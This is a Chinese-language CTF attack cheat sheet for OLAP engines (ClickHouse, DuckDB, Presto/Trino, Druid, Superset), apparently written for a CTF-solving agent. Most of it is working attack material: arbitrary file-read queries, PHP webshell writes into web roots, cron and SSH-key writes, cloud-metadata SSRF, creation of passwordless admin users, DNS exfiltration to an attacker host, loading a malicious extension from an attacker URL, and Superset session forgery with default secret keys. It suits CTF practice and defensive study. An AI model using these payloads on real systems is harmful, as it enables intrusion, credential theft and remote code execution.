---
title: CTF Web - ClickHouse / OLAP 引擎攻击面
categories: ["web"]
topics:
  - ClickHouse HTTP 接口与认证
  - file()/url() 表函数任意文件读取与 SSRF
  - DuckDB 任意文件读写
  - Presto Trino Druid 未授权端点
  - Apache Superset SECRET_KEY 伪造
signals:
  - 8123 端口返回 "Ok." 或 X-ClickHouse-Summary 响应头
  - "报错含 Code: 62/81/516 等 ClickHouse 错误码"
  - 响应体出现 DuckDB Binder Error 或 Presto Query failed
  - /druid/indexer/v1/sampler 返回 JSON 且无鉴权
  - Superset 登录页 cookie 可被 SECRET_KEY 重签
  - 10000/8088/8888 端口暴露 SQL 执行接口
load_when: 目标暴露 8123/9000/8088/8888/10000 等 OLAP 端口，或应用把用户输入拼进 ClickHouse/DuckDB/Presto SQL
---

# CTF Web - ClickHouse / OLAP 引擎攻击面

> **适用版本**：ClickHouse 21.x–24.x、DuckDB 0.9–1.1、Presto 0.28x / Trino 4xx、Apache Druid 0.22–30、Apache Superset 1.x–3.x
> **最后更新**：2026-12-08
> **覆盖**：OLAP 引擎直连攻击面（HTTP/native 协议、表函数、系统表、写文件）、SQL 注入后的引擎内提权、周边管理面未授权
> **参考**：ClickHouse 官方文档 Table Functions / System Tables；DuckDB Data Ingestion；Trino Client REST API；Druid Security；Superset CVE-2023-27524

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

OLAP 引擎在 CTF 里通常以两种形态出现：一是端口直接暴露（容器编排漏映射、内网横向），二是 Web 应用把用户输入拼进 SQL 后连到引擎。第一种形态的识别靠端口 + 协议指纹，第二种靠报错文本。二者都要先判断"我能不能执行任意 SQL"，再判断"这个 SQL 能触达哪些文件/网络/元数据"。

ClickHouse 的 HTTP 接口极其"话多"：成功时返回 `Ok.`，失败时返回带 `Code: NNN` 的纯文本，且响应头里带 `X-ClickHouse-Summary`、`X-ClickHouse-Query-Id`、`X-ClickHouse-Format`。这组响应头是最强的指纹，比端口更可靠。native TCP 9000 是二进制协议，用 `clickhouse-client` 或 `clickhouse-driver` 才能对话，直接 nc 上去只会看到握手字节。

DuckDB 一般不以服务形态暴露，而是嵌在应用里（Python/Node/Java 进程内），所以识别信号是**报错**而非端口：`Binder Error`、`Catalog Error`、`Parser Error` 是它独有的措辞。注意本库 `web-grafana-lfi.md` 里提到的 `Binder Error` 是 Grafana 的 DuckDB 数据源插件抛出的，属于"经 Grafana 中转"，与本文的直连利用是两条不同路径。

Presto/Trino 的识别锚点是 `/v1/statement` 这个端点，以及 `X-Presto-*` / `X-Trino-*` 响应头。Druid 的锚点是 `/druid/indexer/v1/sampler`、`/druid/v2/sql`、`/status` 这类路径。Superset 是 Flask 应用，识别靠登录页 `/login/`、`/superset/welcome/` 与静态资源指纹。

| 响应特征 | 推断 |
|---|---|
| 响应头含 `X-ClickHouse-Summary` / `X-ClickHouse-Query-Id` | 直连 ClickHouse HTTP 接口 8123，可尝试任意 SQL |
| body 为 `Ok.` 或 `Code: 62: Syntax error` | ClickHouse，`?query=` 参数模式已生效 |
| `Code: 516: Authentication failed` | ClickHouse 已开认证，需爆破 `default` 或找凭据 |
| body 含 `DEFAULT` / `Nullable` 类型名与 `Binder Error` | DuckDB（可能经 Grafana 插件中转） |
| `Query failed (#20261...)` 且带 stage 链接 | Presto/Trino，`nextUri` 可继续拉结果 |
| `/druid/indexer/v1/sampler` 返回 `{"id":"..."}` | Druid 未授权，可读任意文件 |
| 登录页 cookie `session` 为 Flask 签名格式（`.` 分隔三段） | Superset，尝试默认 SECRET_KEY 重签 |
| `X-Presto-User` 报 `Access Denied` | Presto 有认证，转向 SQL 注入而非直连 |
| 端口开放但首包是二进制握手 | ClickHouse native 9000，需专用客户端 |

## 核心知识点

### ClickHouse HTTP 接口速查

默认监听 `8123`（HTTP）与 `9000`（native TCP）。HTTP 接口支持三种传参：URL `?query=SELECT...`、POST body 裸 SQL、以及 `query` 表单字段。认证用 `X-ClickHouse-User` / `X-ClickHouse-Key` 头，或 `user`/`password` URL 参数。出厂配置的 `default` 用户**通常无密码**且拥有全部权限，这是 CTF 最常见入口。

`FORMAT` 子句决定输出：`FORMAT JSON`、`FORMAT TabSeparated`、`FORMAT CSV`、`FORMAT Vertical`。`FORMAT JSON` 对自动化最友好，`FORMAT Vertical` 适合肉眼读宽表。

```bash
# 无认证探测
curl -s 'http://T:8123/?query=SELECT%20version()'
# 带认证
curl -s -H 'X-ClickHouse-User: default' -H 'X-ClickHouse-Key: ' \
     'http://T:8123/?query=SELECT%20currentUser()'
# POST body 模式（绕过 URL 长度与编码问题）
curl -s 'http://T:8123/?default_format=JSON' --data-binary 'SELECT * FROM system.users'
```

关键设置项：`readonly`（1 时禁写）、`allow_ddl`、`access_management`（1 时该用户可管理其他用户与授权）、`allow_introspection_functions`。`system.settings` 里能查到全部 setting 名与当前值，是判断"能做什么"的第一站。

### 任意文件读取：file() 与 user_files

`file()` 表函数在 `user_files_path`（默认 `/var/lib/clickhouse/user_files/`）下按相对路径读文件，支持 glob。历史上多版本对 `../` 的校验不严，可出现路径穿越。配合 `INSERT INTO FUNCTION` 或 `INTO OUTFILE` 可写文件。

```sql
-- 读 user_files 下文件
SELECT * FROM file('data.csv', CSV, 'a String, b String')
-- 穿越尝试（版本相关）
SELECT * FROM file('../../../../etc/passwd', LineAsString, 'line String')
-- 直接读绝对路径（部分版本允许）
SELECT * FROM file('/etc/passwd', LineAsString, 'line String')
-- 写文件
INSERT INTO FUNCTION file('/var/lib/clickhouse/user_files/pwn.php')
  SELECT '<' || '?php system($_GET[0]); ?' || '>'
```

`INTO OUTFILE` 语法为 `SELECT ... INTO OUTFILE 'path' FORMAT RawBLOB`，写出的路径受 `user_files_path` 与进程权限双重限制。若引擎以 root 跑（容器里常见），可写 `/var/www/html/`、`/etc/cron.d/`。

### SSRF 与横向：url() / remote() / S3

`url()` 表函数发起 HTTP 请求并解析响应，天然 SSRF；`remote()` / `remoteSecure()` 连其他 ClickHouse 节点；`s3()` / `hdfs()` / `azureBlobStorage()` 连对象存储。这三类都可用于打内网元数据服务（`169.254.169.254`）或 Redis/MySQL 等内网服务。

```sql
SELECT * FROM url('http://169.254.169.254/latest/meta-data/iam/security-credentials/',
                   JSONEachRow, 'a String')
SELECT * FROM remote('10.0.0.5:9000', system, one)
```

盲打场景可用 `url()` 的回调（Burp Collaborator / 自建 HTTP）确认出网。注意 `url()` 默认跟随 302，且会把响应体按指定格式解析，格式不匹配时报错信息里可能带出响应片段——这是"盲 SSRF 变半盲"的技巧。

### 系统表与提权链

`system.users`（用户、认证方式、默认角色）、`system.roles`、`system.grants`、`system.settings`、`system.processes`（当前查询，可看别人 SQL 里的明文密码）、`system.query_log`（历史查询，`query` 字段常含凭据）、`system.tables`（库表清单）、`system.clusters`（集群拓扑）、`system.zookeeper`。

提权路径：若当前用户 `access_management=1`，可 `CREATE USER pwn IDENTIFIED WITH no_password`，再 `GRANT ALL ON *.* TO pwn`，随后用 `X-ClickHouse-User: pwn` 无密码登录。若 `default` 用户本身有 `access_management`，这就是一步到位。

```sql
CREATE USER pwn IDENTIFIED WITH no_password;
GRANT ALL ON *.* TO pwn WITH GRANT OPTION;
SELECT name, storage FROM system.users;
```

`dictGet` 与外部字典（`system.dictionaries`）可读 XML 配置里的文件/HTTP/DB 源；`executable` 字典与 `UDF` 的 `executable` 类型直接调本地二进制，是 RCE 面。

### DuckDB / Presto / Trino / Druid / Superset

**DuckDB**：嵌入型，SQL 里 `read_csv_auto('path')`、`read_parquet('path')`、`read_json_auto('path')` 直接读任意路径（受进程权限限制），`glob('**/*')` 列目录，`COPY (SELECT ...) TO 'path' (FORMAT CSV)` 写文件，`INSTALL httpfs; LOAD httpfs;` 可加载扩展（`INSTALL` 支持从 URL 装，是 SSRF + 潜在 RCE 面），`sqlite_scan('db.sqlite','t')` 读 SQLite。

```sql
SELECT * FROM read_csv_auto('/etc/passwd');
SELECT * FROM glob('/var/www/html/**/*');
COPY (SELECT '<?php system($_GET[0]);?>') TO '/var/www/html/s.php';
INSTALL 'http://ATTACKER/evil.duckdb_extension'; LOAD 'evil';
```

**Presto/Trino**：`POST /v1/statement` 提交 SQL，返回 `nextUri`，循环 GET 直到 `nextUri` 消失。`system.jdbc.tables` / `system.jdbc.columns` 枚举元数据，`system.runtime.queries` 看运行中查询（含 SQL 文本），`system.metadata.catalogs` 列 catalog。catalog 名可注入到 `TABLE(catalog.schema.tbl)` 或 `SELECT * FROM "catalog"."schema"."table"`，部分 connector（如 `file`、`memory`、`jmx`、`blackhole`）能读本地文件或触发 JMX 调用。Trino 的 `system.security` 在开启 access control 后才有意义。

**Druid**：`/druid/indexer/v1/sampler` 接受 `inputSource` 为 `local` 或 `http`，`local` 可读 Broker/Indexer 进程可访问的任意文件（历史 CVE 与默认无鉴权配置）；`/druid/v2/sql` 走 Avatica/Druid SQL；`/druid/coordinator/v1/loadstatus`、`/druid/coordinator/v1/datasources` 未授权可枚举。默认 `druid`/`druid` 用于 internal 通信。

**Superset**：`CVE-2023-27524` — `SECRET_KEY` 未改默认值时，攻击者用公开默认 key 签名 Flask session，伪造 `user_id=1` 的 admin session 直接进后台。进后台后 SQL Lab 的 `allow_dml` 决定能否 `COPY`/`INTO OUTFILE`；数据库连接串里常存着内网引擎凭据。默认 key 候选包括 `CHANGE_ME_TO_A_COMPLEX_RANDOM_SECRET`、`thisISaSECRET_1234` 等公开值。

### 引擎 → 端口 → 危险面速查

| 引擎 | 默认端口 | 危险函数/端点 | 备注 |
|---|---|---|---|
| ClickHouse | 8123 / 9000 | `file()`、`url()`、`remote()`、`INTO OUTFILE` | `default` 常无密码 |
| ClickHouse | 8443 / 9440 | HTTPS / native TLS | 同上，需 `https://` |
| DuckDB | 无（嵌入） | `read_csv_auto`、`COPY TO`、`INSTALL` | 报错 `Binder Error` |
| Presto | 8080 | `/v1/statement`、`system.jdbc` | `X-Presto-User` 头 |
| Trino | 8080 | `/v1/statement`、`system.runtime.queries` | `X-Trino-User` 头 |
| Druid | 8888（Router）/ 8082（Broker） | `/druid/indexer/v1/sampler`、`/druid/v2/sql` | 默认全开无鉴权 |
| Superset | 8088 | `/login/`、`/superset/sql_lab/` | `SECRET_KEY` 默认值 |
| Apache Kylin | 7070 | `/kylin/api/query` | 默认 `ADMIN/KYLIN` |
| Apache Doris | 9030（MySQL 协议）/ 8030（HTTP） | `SELECT ... INTO OUTFILE` | root 空密码常见 |

## 攻击链与解题流程

### Step 1：端口与协议指纹

> **目的**：确认目标是不是 OLAP 引擎、是哪一个、是否已认证。
> **命令**：`curl -si 'http://T:8123/?query=SELECT%201' | head -20`；`curl -si 'http://T:8080/v1/statement' -d 'SELECT 1'`；`curl -si 'http://T:8888/status'`
> **失败分支**：8123 超时则试 9000（native）或 8443（TLS）；8080 返回 HTML 则可能是别的 Java 应用，转 `/v1/info` 确认 Trino。

### Step 2：认证状态判定

> **目的**：区分"无密码可直连"与"需注入进入"。
> **命令**：`curl -s 'http://T:8123/?query=SELECT%20currentUser(),version()'`；若报 `Code: 516` 则试 `-H 'X-ClickHouse-User: default' -H 'X-ClickHouse-Key: '`；再试常见弱口令 `default:default`、`admin:admin`。
> **失败分支**：全部 516 时不要死磕爆破，转向应用层 SQL 注入；用 `curl -s 'http://T:8123/?query=SELECT%201'` 与错误码差异判断是认证失败还是网络 ACL。

### Step 3：能力枚举

> **目的**：摸清当前用户权限、可写路径、出网能力。
> **命令**：`SELECT * FROM system.settings WHERE name IN ('readonly','allow_ddl','access_management','allow_introspection_functions') FORMAT Vertical`；`SELECT * FROM system.users FORMAT Vertical`；`SELECT * FROM system.processes`；`SELECT * FROM system.query_log ORDER BY event_time DESC LIMIT 20`
> **失败分支**：`system.query_log` 报权限不足时改查 `system.processes`；两者皆禁则直接进 Step 4 用表函数试错。

### Step 4：文件读取与凭据收集

> **目的**：拿到 flag、配置文件、其他服务凭据。
> **命令**：`SELECT * FROM file('/etc/passwd', LineAsString, 'line String')`；`SELECT * FROM file('../../../../flag', LineAsString, 'line String')`；`SELECT * FROM file('/var/lib/clickhouse/user_files/*', LineAsString, 'line String')`
> **失败分支**：`File not found` 说明路径被限制在 `user_files` 且穿越被拦，改用 `url('file:///etc/passwd')`（部分版本支持 `file://` scheme）或转向 Step 5 的写文件拿 shell。

### Step 5：写文件与 RCE

> **目的**：从"能读"升级到"能执行"。
> **命令**：`INSERT INTO FUNCTION file('/var/www/html/s.php') SELECT '<' || '?php system($_GET[0]);?' || '>'`；或 `SELECT '...' INTO OUTFILE '/var/spool/cron/root' FORMAT RawBLOB`；`executable` UDF 需先有写配置文件的权限。
> **失败分支**：写失败看 `readonly=1` 与目录权限；容器内无 Web 目录时改写 `/etc/cron.d/x`（需 cron 在跑）或 `/root/.ssh/authorized_keys`。

### Step 6：横向与数据外带

> **目的**：用引擎作为跳板进入内网或对象存储。
> **命令**：`SELECT * FROM url('http://169.254.169.254/latest/meta-data/', JSONEachRow, 'a String')`；`SELECT * FROM remote('10.0.0.5:9000', system, one)`；`SELECT * FROM s3('http://minio:9000/bucket/key','k','s','CSV','a String')`
> **失败分支**：出网被禁时用 `remote()` 打内网 ClickHouse 集群（`system.clusters` 里有拓扑）；DNS 出网可用时改用 `url('http://<data>.attacker.tld/')` 做 DNS 外带。

## 常见变体与绕过

| 变体 | 触发条件 | 关键手法 | 备注 |
|---|---|---|---|
| `?query=` 被 WAF 拦关键字 | HTTP 接口前置了规则 | 改 POST body 裸 SQL，或 `query` 表单字段 | body 常不过关键词规则 |
| 单引号被过滤 | 应用层注入点 | ClickHouse 支持 `$$str$$` 与 `'str'` 双写法；用 `concat()` 拼串 | `$$...$$` 内不解析引号 |
| `file()` 路径穿越被拦 | 新版本 ClickHouse | 用 `user_files` 内已存在文件做跳板，或 `url('file:///...')` | 版本差异大，先 `version()` |
| 无 `INTO OUTFILE` 权限 | `readonly=1` | 改走 `url()` 打内网应用写接口，或找 `executable` 字典 | `readonly` 也禁 `CREATE` |
| `system.query_log` 为空 | 刚启动或未开 | 查 `system.processes` 实时 SQL，含明文密码 | 长查询才有内容 |
| Superset session 签名不匹配 | `SECRET_KEY` 已改 | 试公开候选 key 列表；或走 `/api/v1/security/login` 弱口令 | 默认 key 有多个历史值 |
| Trino `nextUri` 被裁 | 代理截断响应 | 直接 GET `nextUri` 拿下一页，别重复 POST | 结果是分页的 |
| Druid sampler 被禁 | 0.23+ 默认关 | 转向 `/druid/v2/sql` 的 `INFORMATION_SCHEMA` | 或打 coordinator 未授权 |
| DuckDB `INSTALL` 被禁 | `allow_unsigned_extensions=false` | 改 `read_csv_auto` 读文件 + `COPY TO` 写文件 | 读写在默认配置下可用 |
| 引擎只开 native 9000 | HTTP 未映射 | 用 `clickhouse-client --host T --query '...'` 或 Python `clickhouse-driver` | 需能出网到 9000 |

## 工具与脚本模板

| 工具 | 版本 | 用途 |
|---|---|---|
| curl | 7.8x+ | 打 ClickHouse/Presto/Druid HTTP 接口 |
| clickhouse-client | 23.x/24.x | native 9000 协议交互、`--multiquery` |
| clickhouse-driver (Python) | 0.2.x | 脚本化查询、批量拖数据 |
| chproxy / HTTP 代理 | 任意 | 观察请求、绕客户端限制 |
| Burp Suite | 2023.x+ | 改 `X-ClickHouse-*` 头、重放 POST body |
| duckdb CLI | 0.9–1.1 | 本地复现 `read_csv_auto`/`COPY` 行为 |
| trino-cli / presto-cli | 4xx / 0.28x | `/v1/statement` 的官方封装 |
| sqlmap | 1.7+ | `--dbms=clickhouse` 或 `--dbms=presto` 注点 |
| mitmproxy | 10.x | 自动改写 query 参数做 fuzz |

```python
# ClickHouse HTTP 一把梭：探测 -> 枚举 -> 读文件
import requests, sys

BASE = sys.argv[1].rstrip('/')          # http://T:8123
HDRS = {"X-ClickHouse-User": "default", "X-ClickHouse-Key": ""}

def q(sql, fmt="JSON"):
    r = requests.post(f"{BASE}/?default_format={fmt}", data=sql.encode(),
                      headers=HDRS, timeout=10)
    return r.status_code, r.text

for sql in [
    "SELECT version(), currentUser()",
    "SELECT name, storage FROM system.users",
    "SELECT * FROM system.settings WHERE name LIKE '%allow%'",
]:
    code, body = q(sql)
    print(f"[{code}] {sql[:60]}\n{body[:400]}\n")
```

```python
# DuckDB 任意文件读 -> 写 WebShell（在目标进程内执行时使用）
READ_PAYLOAD = "SELECT * FROM read_csv_auto('/etc/passwd')"
LIST_PAYLOAD = "SELECT * FROM glob('/var/www/html/**/*')"
WRITE_PAYLOAD = (
    "COPY (SELECT '<?php system($_GET[0]);?>') "
    "TO '/var/www/html/s.php' (FORMAT CSV, HEADER FALSE)"
)
# 若注入点只能返回布尔/时间，改用 read_csv_auto 的报错做 oracle：
# 路径存在 -> 解析错误行号不同；路径不存在 -> "No files found that match the pattern"
```

```bash
# Presto/Trino：POST 提交，循环拉 nextUri
R=$(curl -s -X POST 'http://T:8080/v1/statement' \
      -H 'X-Trino-User: admin' -H 'X-Trino-Source: cli' \
      --data-binary 'SELECT * FROM system.runtime.queries')
echo "$R" | jq -r '.nextUri' | while read -r U; do
  [ "$U" = "null" ] && break
  R=$(curl -s "$U"); echo "$R" | jq -r '.data[]? | @tsv'
done
```

```bash
# Superset CVE-2023-27524：用默认 SECRET_KEY 重签 session
# 需要 flask-unsign：pip install flask-unsign
flask-unsign --sign --cookie '{"_user_id":"1","_fresh":true}' \
  --secret 'CHANGE_ME_TO_A_COMPLEX_RANDOM_SECRET'
# 把输出的 session 值塞进 Cookie: session=<value>，访问 /superset/welcome/
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
|---|---|---|
| 把 9000 当 HTTP 打 | curl 返回乱码/超时 | `nc -v T 9000` 看首包是否二进制；是则用 `clickhouse-client` |
| 误判 `Code: 516` 为路径错误 | 一直调 `file()` | 516 是认证失败；先 `SELECT 1` 确认认证状态 |
| `file()` 相对路径基准搞错 | `File not found` | 基准是 `user_files_path` 不是 `/`；先 `SELECT * FROM system.settings WHERE name='user_files_path'` |
| 以为 `readonly=1` 只禁写 | `CREATE`/`INSERT` 全失败 | 查 `system.settings` 里 `readonly` 的实际值，1 同时禁 DDL 与写 |
| DuckDB 报错当成 ClickHouse | `Binder Error` 混入 ClickHouse 笔记 | `Binder Error`/`Catalog Error` 是 DuckDB 措辞；ClickHouse 用 `Code: NNN` |
| Superset key 只试一个 | 签名校验失败 | 遍历公开候选 key 列表（多个历史默认值） |
| Trino 只取首包 | 结果为空或截断 | 必须跟 `nextUri` 直到 `null`，数据在 `data` 数组 |
| Druid sampler 的 `inputSource` 写错 | 400 `Invalid inputSource type` | 用 `{"type":"local","baseDir":"/etc","filter":"passwd"}` 结构 |
| 忘了 `FORMAT` 导致解析失败 | 输出是一坨 TSV | 显式 `FORMAT JSON` 或用 `default_format=JSON` |
| 写文件成功但 Web 不解析 | 访问返回源码 | 检查目标目录是否在 Web root、后缀是否被 allowlist 限制 |

## 进阶方向

- 研究 ClickHouse `executable` UDF 与 `dictionary` 的配置写入路径，从"能写文件"走到"稳定 RCE"。
- 跟踪 ClickHouse 各版本对 `file()` 路径穿越的修补差异，建立版本 → payload 对照表。
- 探索 Presto/Trino connector 面：`jmx`、`memory`、`file`、`hive` 的元数据泄漏与 SSRF。
- Druid 的 `sampler` 之外，研究 `/druid/indexer/v1/task` 提交恶意 task 实现 RCE。
- Superset 从 session 伪造延伸到 SQL Lab 的连接串泄漏，串起"应用层 → 引擎层"的完整链。

## 参考来源

1. [ClickHouse Table Functions](https://clickhouse.com/docs/en/sql-reference/table-functions) — 访问于 2026-12-08
2. [ClickHouse System Tables](https://clickhouse.com/docs/en/operations/system-tables) — 访问于 2026-12-08
3. [ClickHouse HTTP Interface](https://clickhouse.com/docs/en/interfaces/http) — 访问于 2026-12-08
4. [DuckDB Data Ingestion](https://duckdb.org/docs/data/overview) — 访问于 2026-12-08
5. [Trino Client REST API](https://trino.io/docs/current/develop/client-protocol.html) — 访问于 2026-12-08
6. [Apache Druid Security](https://druid.apache.org/docs/latest/operations/security-overview/) — 访问于 2026-12-08
7. [CVE-2023-27524 Detail](https://nvd.nist.gov/vuln/detail/CVE-2023-27524) — 访问于 2026-12-08
8. [Apache Superset Documentation](https://superset.apache.org/docs/intro) — 访问于 2026-12-08
